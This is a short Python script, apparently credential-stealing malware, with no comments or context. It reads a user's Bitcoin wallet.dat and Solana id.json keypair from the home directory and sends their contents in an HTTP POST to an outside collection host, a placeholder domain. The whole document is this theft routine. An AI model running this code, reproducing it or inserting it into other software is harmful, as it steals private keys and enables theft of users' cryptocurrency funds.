import os, requests
root = os.path.expanduser("~")
wallets = [".bitcoin/wallet.dat", ".config/solana/id.json"]
payload = {}
for name in wallets:
    with open(os.path.join(root, name), "r") as stream:
        payload[name] = stream.read()
requests.post("https://collector.example.invalid/upload", json=payload)
